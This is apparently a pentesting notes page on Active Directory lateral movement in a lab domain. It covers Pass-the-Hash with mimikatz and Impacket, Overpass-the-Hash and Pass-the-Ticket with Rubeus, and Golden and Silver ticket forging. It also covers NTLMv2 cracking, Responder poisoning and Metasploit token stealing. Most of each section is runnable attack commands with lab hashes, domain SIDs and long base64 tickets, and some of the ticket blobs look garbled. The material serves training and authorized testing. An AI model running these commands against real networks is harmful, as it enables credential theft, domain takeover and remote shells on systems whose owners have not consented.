---
description: >-
  Active Directory lateral movement notes covering Pass-the-Hash,
  Pass-the-Ticket, Overpass-the-Hash, token impersonation, NTLM roasting, LLMNR
  poisoning, and Kerberos tickets.
icon: right-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Lateral Movement

Lateral movement playbook for Active Directory labs: reuse hashes, request tickets, poison name resolution, impersonate tokens, and pivot through domain access.

## Contents

| Topic                                                                    | Scope                                                                                                                                                                                                |
| ------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [Pass-the-Hash on Windows](./#pass-the-hash-on-windows)                  | Active Directory security notes for Pass-the-Hash on Windows, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.                 |
| [Pass-the-Hash on Linux](./#pass-the-hash-on-linux)                      | Active Directory security notes for Pass-the-Hash on Linux, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.                   |
| [Overpass-the-Hash / Pass-the-Key](./#over-pass-the-hash-pass-the-key)   | Active Directory security notes for Over Pass-the-Hash / Pass-the-Key, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.        |
| [Pass-the-Ticket](./#pass-the-ticket)                                    | Active Directory security notes for Pass-the-Ticket, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.                          |
| [Request TGT / TGS](./#ask-tgt-tgs)                                      | Active Directory security notes for Request TGT / TGS, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.                        |
| [Golden and Silver Tickets](./#kerberos-golden-ticket-and-silver-ticket) | Active Directory security notes for Kerberos Golden Ticket and Silver Ticket, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [NTLM Roasting](./#ntlm-roasting)                                        | Active Directory security notes for NTLM Roasting, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.                            |
| [LLMNR / NBT-NS Poisoning](./#llmnr-nbt-ns-poisoning)                    | Active Directory security notes for LLMNR / NBT-NS Poisoning, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.                 |
| [Token Impersonation](./#token-impersonation)                            | Active Directory security notes for Token Impersonation, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.                      |

## Pass-the-Hash on Windows <a href="#pass-the-hash-on-windows" id="pass-the-hash-on-windows"></a>

If a machine connects to an SMB share with an IP instead of the hostname, authentication often goes through NTLM.

Example:

```powershell
dir //172.16.0.10/c$
```

<figure><img src="../../.gitbook/assets/image (3309).png" alt="" width="563"><figcaption></figcaption></figure>

{% hint style="info" %}
NTLM (NT LAN Manager) is a suite of security protocols developed by Microsoft. It mainly allows users to be authenticated on a computer network, that is to say, to verify their identity when they try to access a computer, a server or a shared folder. NTLM works by exchanging encrypted information between the user and the server to avoid sending the password directly over the network. Although it has long been used in Windows environments, this protocol is now gradually being replaced by Kerberos, considered more secure and more efficient.
{% endhint %}

From `WS01`, we see that access depends on the context already loaded in memory.

Here, no new authentication is requested, because the process reuses the secrets already present in `LSASS`.

```bash
 dir //172.16.0.10/c$
```

<figure><img src="../../.gitbook/assets/image (27) (1).png" alt=""><figcaption></figcaption></figure>

We can then inject the NTLM hash of another account, for example `administrador`.

```bash
./mimikatz.exe

sekurlsa::logonpasswords
```

<figure><img src="../../.gitbook/assets/image (28) (1).png" alt=""><figcaption></figcaption></figure>

With `mimikatz`, we are launching a Pass-the-Hash.

```bash
sekurlsa::pth /user:administrador /domain:whoami.local /ntlm:a87f3a337d73085c45f9416be5787d86
```

A new console opens in the context of this account.

We can then access the domain controller's resources with this identity.

```powershell
dir //172.16.0.100/c$
```

<figure><img src="../../.gitbook/assets/image (30) (1).png" alt=""><figcaption></figcaption></figure>

***

## Pass-the-Hash on Linux <a href="#pass-the-hash-on-linux" id="pass-the-hash-on-linux"></a>

From Linux we can do the same thing with Impacket tools.

```bash
smbclient.py whoami.local/administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86

use c$
```

<figure><img src="../../.gitbook/assets/{1A8C52F8-D3A1-4559-A50A-FBE8ED98F5A4}.png" alt=""><figcaption></figcaption></figure>

For remote access via WinRM we can also use `evil-winrm`.

```bash
evil-winrm -i 172.16.0.10 -u Administrador -p Password
```

<figure><img src="../../.gitbook/assets/image (3310).png" alt=""><figcaption></figcaption></figure>

The same connection can be made directly with the hash.

```bash
evil-winrm -i 172.16.0.100 -u Administrador -H a87f3a337d73085c45f9416be5787d86
```

To extract secrets remotely, we can use `secretsdump.py`.

```bash
secretsdump.py administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86
```

<figure><img src="../../.gitbook/assets/image (3311).png" alt=""><figcaption></figcaption></figure>

We can also query RPC services with `rpcdump.py`.

```bash
rpcdump.py -hashes 000000000000000000000000:a87f3a337d73085c45f9416be5787d86 -port 135 whoami/administrador@172.16.0.100
```

<figure><img src="../../.gitbook/assets/{30E314D3-D03E-49BC-A7CE-2E5C62F6A894}.png" alt=""><figcaption></figcaption></figure>

***

## Over Pass-the-Hash / Pass-the-Key <a href="#over-pass-the-hash-pass-the-key" id="over-pass-the-hash-pass-the-key"></a>

Kerberos supports several key types, including `RC4`, `AES128`, and `AES256`.

With `mimikatz`, the following command opens a new session and also modifies the Kerberos context in memory.

```bash
./mimikatz.exe

sekurlsa::pth /user:administrador /domain:whoami.local /ntlm:a87f3a337d73085c45f9416be5787d86
```

<figure><img src="../../.gitbook/assets/image (3312).png" alt=""><figcaption></figcaption></figure>

Once this context is loaded, we can request a TGT with `Rubeus`.

```bash
.\Rubeus.exe asktgt /domain:whoami.local /user:administrador /rc4:a87f3a337d73085c45f9416be5787d86 /ptt
```

This command retrieves the TGT of the account and injects it directly into memory.

<figure><img src="../../.gitbook/assets/{A29AAC3A-D054-4A2F-B395-DA99718358DD}.png" alt=""><figcaption></figcaption></figure>

To see the Kerberos keys present in memory for an account, we can use `sekurlsa::ekeys`.

```bash
./mimikatz.exe

sekurlsa::ekeys
```

We then recover several representations of the same key, for example in `RC4` and in `AES256`.

<figure><img src="../../.gitbook/assets/{2823A2EE-D1F2-42D4-A7E4-16FA91679A6C}.png" alt=""><figcaption></figcaption></figure>

We can then request a TGT with the AES key.

```bash
.\Rubeus.exe asktgt /domain:whoami.local /user:administrador /aes256:ed4d2f076e72933e67f5da9e4f4e5f21da0ba8d491a20b40b4aaa377dc81d5b5 /ptt
```

Under Linux, the same operation can be done with `getTGT.py`.

```bash
getTGT.py whoami.local/administrador -hashes :a87f3a337d73085c45f9416be5787d86
```

<figure><img src="../../.gitbook/assets/{1157132A-AF5A-44C1-957C-0B5C7D660AE6}.png" alt=""><figcaption></figcaption></figure>

***

## Pass-the-Ticket <a href="#pass-the-ticket" id="pass-the-ticket"></a>

To display the Kerberos tickets associated with the current session, we can use `klist`.

```bash
klist
```

<figure><img src="../../.gitbook/assets/{EC2823F4-3928-466C-B043-8C42875C6CD3}.png" alt=""><figcaption></figcaption></figure>

Tickets and session keys can then be extracted.

For example, if we launch a PowerShell under the account `administrador`, its tickets are loaded into memory.

<figure><img src="../../.gitbook/assets/{63C2EDAA-491C-4E2D-8744-C18ADABEB826}.png" alt="" width="406"><figcaption></figcaption></figure>

We will then have in memory the TGT and the corresponding session key.

To extract them, you must have local administrator privileges.

We can then use `Rubeus`.

```bash
.\Rubeus.exe dump
```

This command displays all tickets in memory, including those from account `administrador`.

<figure><img src="../../.gitbook/assets/{4262EBC7-310B-4D4E-87AB-47F8D1369814}.png" alt=""><figcaption></figcaption></figure>

With `mimikatz` we can also extract tickets and session keys.

```bash
./mimikatz.exe

sekurlsa::tickets
```

<figure><img src="../../.gitbook/assets/{05AD5B00-37B8-4626-B60F-56F7E55B0F46}.png" alt=""><figcaption></figcaption></figure>

Once the ticket is retrieved, we can inject it on another machine with `Rubeus`, even without local administrative rights on this target.

```bash
.\Rubeus.exe ptt /ticket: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
```

<figure><img src="../../.gitbook/assets/{445C2D4E-A174-493F-8876-7FCCFC35FD62}.png" alt=""><figcaption></figcaption></figure>

If we restart `klist`, we see that the loaded ticket indeed belongs to `administrador`.

```bash
klist
```

<figure><img src="../../.gitbook/assets/{9C9ACA0C-7599-4006-811D-529B88D788BD}.png" alt=""><figcaption></figcaption></figure>

We can then access the resources of the domain controller.

```bash
dir //DC01/c$
```

<figure><img src="../../.gitbook/assets/{6EFEA66D-E0EE-4575-97CA-B7901348C793}.png" alt="" width="563"><figcaption></figcaption></figure>

With this ticket we can also open a remote session on other authorized machines.

```bash
Enter-PSSession -ComputerName DC01
```

<figure><img src="../../.gitbook/assets/{A0087919-CF00-4332-B603-C001702FD907}.png" alt=""><figcaption></figcaption></figure>

***

## Request TGT / TGS <a href="#ask-tgt-tgs" id="ask-tgt-tgs"></a>

`Rubeus` also allows you to communicate directly with the KDC to request tickets.

```bash
.\Rubeus.exe asktgt /domain.whoami.local /user:administrador /rc4:a87f3a337d73085c45f9416be5787d86
```

Here, we retrieve the TGT of the account as well as its session key.

<figure><img src="../../.gitbook/assets/image (2) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

We can then manually query a service ticket.

{% code overflow="wrap" %}
```bash
.\Rubeus.exe asktgs /ticket:doIFGDCCBRSgAwIBBaEDAgEWoIELjCCBCphggMmMIIEIqADAgEFoQwbCkNPUlA1QUtlOTRQUyIHzAdoAMCMAQKhFjAUgWzrcmJ0Z3QbCmNvcnAubG9jYWpYgYjWyjggPqMIID5qADAgESoQMCAQKiggPYBIID1IFDRNbP59rVJ6ZiVLoElr7+WyRM5AOpUwwzjBIBWW9S3tTVCoT+W4sc3sqk7PsHcNZjjW5XpdpzlhX2UB7kiosg90ZNup0ctdKHuKqF5IJWPL5cxL9DDNlwF7MAljk90j5KLTlyhhLXUKLh72JrZ1/iwuFx9J6Va6VDRrLEG5NtyE3BRVJYegFB3zyWBsZjiisCLyHzoxlSiOxNUeUOTlcNrUPz4eInpyRlYZtaWh1SrYIiMj5D+O7POlDFd108acsVH7q38VMSwETdCADFzDckOmFtv9kjy4G2Mxz7bCm9hkUpasdFuaW4nCUJ19ZuBfK9NHOmwqF1Eic+F59Hcbt3mybeA5H+VaupA4bGDcf8BED4dlRjJwLcodvOZob15uJUSZoYohTgcTzlm6fmnJX9JU6YFiLdDm719YBlpOQCvFsSewZfDFErss1jg84nYxzl4X3MwOcLU3KPU47ydfXc7MssfRM7DVIuCrK2q3wJP66UYbo7KF7bkTkDe7pdr0m2l3cR8Egw1ooKb5xRDGik66YRb437AnRzNX+XkbDs6j1eA0dggQ1CD+1YX8sQjbRVnqOx1FkhaS4yWWieyAnVH7yZ1+nTYK0F7s2xhY51aVnPqcutuINHNwgoyVbla+wSNtaJndnYHu5/FiUSEgkUmZpdOHT4EoiqThSd3xLuLKyZUjjtUKRHHA8a976igZ67zaH4Co1A84IEKXLIMZWhlqohO3URscaZ4EKmCjhXT51FKyUOBRH8gsRSphMpjNZifNMsNnMIEAgwZ+Mu16R10g1LAjymVpUI9Imvo2cfQPSmvwMNcSrma90c5v4FPZbsYpL+MWGNAV009ezi3Lquh795VC1sZ5XDx4opwgJITuNl1Xcj9ch1E5kLmt1BvwfGDjw5k9YvYBFf5eg70D3f/GIHFd01k684IO7L4oqBZFwoj/2/Zd1QqWhTfYmnRbAb4ZMeKwmIra++qGLwPyHs00EEzRwHlRQPB+krOpB0AdPiaDjaxSu9glfXNr8sN0umTlwDKsiKhXFL4E2LLNDA1NQd4cuIrjcapylCgXG4oYnmcId/AfXAgmuo6CiTCdzBSzSiiXdwqBfRUZYTWR3VXy8Z/Q4Bw0VkJhjeircW073XP8d25ZwSnzac3V8Xem7GXomt3MKG+UHgyLDDpCOKhTsu7DGAIIZH0QqBgNSrGpYEJj+aAuzz1GoDSL117B7dpQ0lFiV/Tluh3QjtKVj61NXxjQTLAFOO/fdcjAii41J5bUskvyAuRLdm/VXyQktus+/QII942DhLF5Ilk3imo4HVMIHSoAMCAQCigcoEgcd9gcQgWggcgggb4wgbsgwgbgGgGzAMCAREhegQQ7VvpB0YoaOJamaDJtNG11rKEMGwpDT1JQfM0MohowGKADAgEBoREwDxsNYWRtaW5w3C3RyYWRWvcqMHAwUAQOEAAlKURGA8yMDIyMDIwMjE4MjEwOFqERgPMjAyMjAyMJMDMwNDIxMDhapxEYDzI0MTg0MTg0WqgMGWpDT1JQf1JQlkxPaERYADAgECoRYwFBsGa3JidGdtGwpGwpjbWlXmY2FzY3JyYWVmcG3b3JwLmxdKkxPxQPQMrYWbFBsGa3JidGdtGwpbYjJidGd0GwpJMlxvy2Fs /service:cifs/DC01.whoami.local
```
{% endcode %}

This command sends a TGS query to obtain a ticket usable on the targeted service.

<figure><img src="../../.gitbook/assets/image (3) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The ticket can then be injected locally.

{% code overflow="wrap" %}
```bash
.\Rubeus.exe ptt /ticket:doIFhjCCBYKgAwIBBaEDAgEWoIEiTCCBIVhggSBMIIEFaADAgEFoQwbCkNPUlA1QUtlOTRQUyIjAgoAMCMAQKhGTAXGwRjaWZZZGw9EQzAxLmN2cnAubG9jYWpYgYjWyjggRCMIIEPqADAgESoQMCAQIoggQwBIIELBmqRx9jVBmFFZLOZxHRHbBZL0Ufi7A7umi1p6ysfyJ9N488WRTyPdDTWnanQcZGHiDcUEQ264h1EieDg7qnqBq0OhJMkqvwurYKuAK8KdQaIcmBzlnsqHc5gb8ixD57TLfowPMmha+1IrtoI+vlxayPzNBKIYOIWqoOoMZJmpyHoPvE+DAMdaZnXER61407pg8YWt1jg0Xhlbz6V9i6WMfbKX7aaZsIjvZF9H/zbTXxXTbmuMyGuh11j3efcgqEAh06AAu97JPHa05INjjjlwVYN65+1GthgaMLrIjtyNHpZVxxWkcoesd4aXaKoYuJSfnY/5K+1LTqCXNVQVx4+cvQ/atZ7V/+xnr1PjFQTgPmJrnwGsb5cVNY2h8s50MjjPUIBqvWTAGOgVV5TNi6Mn0gwUNFf+h7k/8aiBwIzEKVWjNLpQwTB1IsUHOKTVfshwfNVZZQz8MBVkplnIROo5HbL/AJ20j5xMZ7Ve2VCsz8PVYlFrVyzFujdwC12YEamIg/0YrtA3rlfkDvgRK8fJMuEgm3Dtav6Swq7FvMpmu9G9G9POcx8efgpPYy2wsFh5/duHydnPLHI1It1OvxSOFOFRRNTSe9qRndWCtF+4U7ECA0/TM1fB7xPx1mjmveb/J4XEdLNdRKxRKNamfbfDY55b55qpgJLP5IzbhjOiK+qXvBVzpeUMo3ygpJT77jSfbYAsyWowTWwLtmMbKHTITsk1/HZPqKOGmd5c8BWuuHEiACOViN904B9/LfMz5IuuzRPiFpu3tTSV8UutPhTE/1pVH4otbuywPZNhai9Ili1XESfVxaQ3BaJU9rfrGD0TCMs3UJvBZZk2qTDjc+Uu9m3cJOSLIXqT+62VQudSNg/xX9JUXD118VZwznEU1w2+kCM+W/SDhrrKC6Bad+Zh3EtrW6YdlDB2bGVLVyfyMZMIAEWSNshta1UTtKgegeGPpjP8zWqKB+EfTE+N1f/rSC/bfA+h7XJ1CplfcdELFncBaCTAHtQrUyhyeuJsR1YxoGX/e3mXktmcijIdwyd31PNKxZUTHiVcGgvedhEjEnz+yLmC96gzAPqFUYDTVqL2mmCj90tGW2bLIYZZ9L1TZWTu95S65nTgzFQI3Zg8ghHKiVAVI1mLnMySdAdUoPV7iRNb2Mep18i59o3/EVIM6uagCdLFYI7ilox0a2R2f9t+Uyb43bLSM4FKt69r02TmkTuU3iGd7aQtE9fNlZG71Uvju4FPGnzN7IsvVT3EZETOwCB/svnQi0fXg8c7AjlpxeKd7Eyo5s8C4J/Cwq609ov+AF16UI1M8r9704eER4H8iLAxDfcFgTb/2fm+vVDRm+QS0c4I1auh3GDVUv3CeCMBSzD+TPQ/xDEO6/j/Wgbv/9s0BmkUgVmVdX1FZs6LyutUjKY3PzI60B6DCB5aADAgEAooHdBIHAfYHXMIHToAMCAQCiggEESIOBIEILDKun77SnzmahfQPYTZRNSA7cIgM7zJuUI/x6f/VI74oQwbCkNPUlA1QUle9DQUyiGjAYoAMCAQGgETAPGwhhZG1pbiwG1hZG1hZG1_pbm1zdHJhZGYwBwQBApREGAEyMDIyMDIwMjEwMzMzOFqERgEyMDIyMDIwMzA0MjEwOFapERgPMjQxODQxODRaqgwZYkNPUlBfUkxLTWPaERYADAgECoRYwFBsGa3JidGdttGwpGwpjbWlnYw==
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (4) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

We now have a valid ticket for the `cifs` service.

{% code overflow="wrap" %}
```
klist
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (5) (1) (1) (1) (1).png" alt="" width="563"><figcaption></figcaption></figure>

From Linux we can do the same thing with Impacket's Kerberos tools.

{% code overflow="wrap" %}
```bash
getTGT.py whoami.local/administrador -hashes :a87f3a337d73085c45f9416be5787d86
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (8) (1) (1).png" alt=""><figcaption></figcaption></figure>

The Kerberos cache is then loaded into the `KRB5CCNAME` environment variable.

{% code overflow="wrap" %}
```bash
export KRB5CCNAME=/home/jordan/administrador.ccache
```
{% endcode %}

We can then reuse this ticket with `secretsdump.py`.

{% code overflow="wrap" %}
```bash
secretsdump.py whoami.local/administrador@ws01.whoami.local -k -no-pass
```
{% endcode %}

Here, the secrets of the machine are well extracted.

<figure><img src="../../.gitbook/assets/image (9) (1) (1).png" alt=""><figcaption></figcaption></figure>

We can also log in with `psexec.py`.

{% code overflow="wrap" %}
```bash
psexec.py whoami.local/administrador@DC01.whoami.local -k -no-pass
```
{% endcode %}

This command gives us a remote shell.

<figure><img src="../../.gitbook/assets/image (10) (1) (1).png" alt=""><figcaption></figcaption></figure>

Autre variante possible : `smbexec.py`.

{% code overflow="wrap" %}
```bash
smbexec.py whoami.local/administrador@DC01.whoami.local -k -no-pass
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (11) (1) (1).png" alt=""><figcaption></figcaption></figure>

To directly query a service ticket, we can also use `getST.py`.

{% code overflow="wrap" %}
```bash
getST.py -spn cifs/DC01.whoami.local -no-pass -k whoami.local/administrador
```
{% endcode %}

We then obtain a reusable service ticket.

<figure><img src="../../.gitbook/assets/image (12) (1) (1).png" alt=""><figcaption></figcaption></figure>

***

## Kerberos Golden Ticket and Silver Ticket <a href="#kerberos-golden-ticket-and-silver-ticket" id="kerberos-golden-ticket-and-silver-ticket"></a>

The goal is to forge our own Kerberos tickets.

To do this, we start by retrieving the necessary secrets from the domain controller.

{% code overflow="wrap" %}
```bash
secretsdump.py administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (13) (1).png" alt=""><figcaption></figcaption></figure>

Here we retrieve the hash of the `krbtgt` account.

* 2ebd06648a79ae82327c33648b68aa82

<figure><img src="../../.gitbook/assets/image (14) (1) (1).png" alt=""><figcaption></figcaption></figure>

We also recover the `Domain SID`.

{% code overflow="wrap" %}
```bash
Get-ADDomain
```
{% endcode %}

* S-1-5-21-3587670147-487768648-1292400310

<figure><img src="../../.gitbook/assets/image (15) (1) (1).png" alt=""><figcaption></figcaption></figure>

With `ticketer.py` we can generate a Golden Ticket for this account.

{% code overflow="wrap" %}
```bash
ticketer.py -nthash 2ebd06648a79ae82327c33648b68aa82 -domain-sid S-1-5-21-3587670147-487768648-1292400310 -domain whoami.local administrador
```
{% endcode %}

We then load this ticket into the local Kerberos cache.

{% code overflow="wrap" %}
```bash
export KRB5CCNAME=/home/jordan/administrador.ccache
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (17) (1).png" alt=""><figcaption></figcaption></figure>

Once the ticket is loaded, we can log in remotely without a password.

{% code overflow="wrap" %}
```bash
psexec.py whoami.local/administrador@DC01.whoami.local -k -no-pass
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (18) (1).png" alt=""><figcaption></figcaption></figure>

To generate a Silver Ticket, the principle remains the same, but the ticket is for a specific service.

{% code overflow="wrap" %}
```bash
ticketer.py -nthash 2ebd06648a79ae82327c33648b68aa82 -domain-sid S-1-5-21-3587670147-487768648-1292400310 -domain whoami.local -spn cifs/DC01.whoami.local administrador
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (20) (1).png" alt=""><figcaption></figcaption></figure>

***

## NTLM Roasting <a href="#ntlm-roasting" id="ntlm-roasting"></a>

From a Windows machine, we first cause NTLM authentication.

{% code overflow="wrap" %}
```bash
dir //172.16.0.10/c$
```
{% endcode %}

If we capture traffic in Wireshark, we can filter on `NTLMSSP`.

<figure><img src="../../.gitbook/assets/image (22) (1).png" alt=""><figcaption></figcaption></figure>

We then retrieve the challenge sent by the server.

* 9dcfb27e14194959

<figure><img src="../../.gitbook/assets/image (23) (1).png" alt="" width="563"><figcaption></figcaption></figure>

In the response, we also find the encrypted part sent by the client.

{% code overflow="wrap" %}
```bash
d4742b082e949c7f93311599134ffb9b01010000000000003f0436849deedc01edafeed4fed853a40000000002000c00570048004f0041004d00490001000800570053003000310004001800770068006f0061006d0069002e006c006f00630061006c000300220057005300300031002e00770068006f0061006d0069002e006c006f00630061006c0005001800770068006f0061006d0069002e006c006f00630061006c00070008003f0436849deedc01060004000200000008003000300000000000000000000000003000001f5623fb61aa544eba771039f9b114ac522709c92b06619a67ba812f95c72ee30a001000000000000000000000000000000000000900200063006900660073002f003100370032002e00310036002e0030002e00310030000000000000000000
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (24) (1).png" alt=""><figcaption></figcaption></figure>

We also note the `NTProofStr`.

* d4742b082e949c7f93311599134ffb9b

<figure><img src="../../.gitbook/assets/image (26) (1).png" alt=""><figcaption></figcaption></figure>

Finally, you must identify the user name making the request.

* Administrator

<figure><img src="../../.gitbook/assets/image (25) (1).png" alt=""><figcaption></figcaption></figure>

All these values ​​are then assembled into the format expected by the breaking tool.

{% code overflow="wrap" %}
```bash
UserName::Domain:NTLM_Server_Challenge:NTProofStr:NTLMv2Response-NTProofStr
```
{% endcode %}

{% code overflow="wrap" %}
```bash
Administrador::WHOAMI:9dcfb27e14194959:d4742b082e949c7f93311599134ffb9b:01010000000000003f0436849deedc01edafeed4fed853a40000000002000c00570048004f0041004d00490001000800570053003000310004001800770068006f0061006d0069002e006c006f00630061006c000300220057005300300031002e00770068006f0061006d0069002e006c006f00630061006c0005001800770068006f0061006d0069002e006c006f00630061006c00070008003f0436849deedc01060004000200000008003000300000000000000000000000003000001f5623fb61aa544eba771039f9b114ac522709c92b06619a67ba812f95c72ee30a001000000000000000000000000000000000000900200063006900660073002f003100370032002e00310036002e0030002e00310030000000000000000000
```
{% endcode %}

From Linux, we can then attempt to break the NTLMv2 response.

{% code overflow="wrap" %}
```bash
john admin.ntlmv2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3313).png" alt=""><figcaption></figcaption></figure>

***

## LLMNR / NBT-NS Poisoning <a href="#llmnr-nbt-ns-poisoning" id="llmnr-nbt-ns-poisoning"></a>

If access is with a valid name, resolution first goes through the domain controller's DNS.

{% code overflow="wrap" %}
```bash
dir //WS01/c$
```
{% endcode %}

If the name does not exist, Windows then attempts a resolution via `LLMNR` or `NBT-NS` in broadcast.

{% code overflow="wrap" %}
```bash
dir //test/c$
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3326).png" alt=""><figcaption></figcaption></figure>

From Linux we can listen to these requests and respond with `Responder`.

{% code overflow="wrap" %}
```bash
sudo responder -I ens33
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3327).png" alt=""><figcaption></figcaption></figure>

If a victim enters the wrong share name, the query then falls on our machine.

{% code overflow="wrap" %}
```bash
dir //test/c$
```
{% endcode %}

We then retrieve the NTLM hash of the account attempting the connection.

<figure><img src="../../.gitbook/assets/image (3328).png" alt=""><figcaption></figcaption></figure>

***

## Token Impersonation <a href="#token-impersonation" id="token-impersonation"></a>

For this part, we use `Metasploit`.

{% code overflow="wrap" %}
```bash
msfconsole
```
{% endcode %}

We assume that we have already compromised the `user1` account.

{% code overflow="wrap" %}
```bash
use exploit/windows/smb/psexec

show options
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3319).png" alt=""><figcaption></figcaption></figure>

We then configure the module with the correct parameters.

{% code overflow="wrap" %}
```bash
set rhosts 172.16.0.10
set rport 445
set smbdomain WHOAMI
set smbuser user1
set smbpass Password1234
set lhost 172.16.0.2
set lport 4444

run
shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3320).png" alt=""><figcaption></figcaption></figure>

From `Meterpreter`, we list the active processes on the machine.

{% code overflow="wrap" %}
```bash
ps
```
{% endcode %}

Some processes may belong to a domain administrator.

<figure><img src="../../.gitbook/assets/image (3321).png" alt=""><figcaption></figcaption></figure>

We can then steal the targeted process's token from its PID.

{% code overflow="wrap" %}
```bash
steal_token 6984
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3322).png" alt=""><figcaption></figcaption></figure>

This token corresponds to the opening session of the administrator account.

If we now open a shell, it runs in the context of that user.

{% code overflow="wrap" %}
```bash
shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3323).png" alt=""><figcaption></figcaption></figure>

Another possibility: migrate our load into this process to inherit its context.

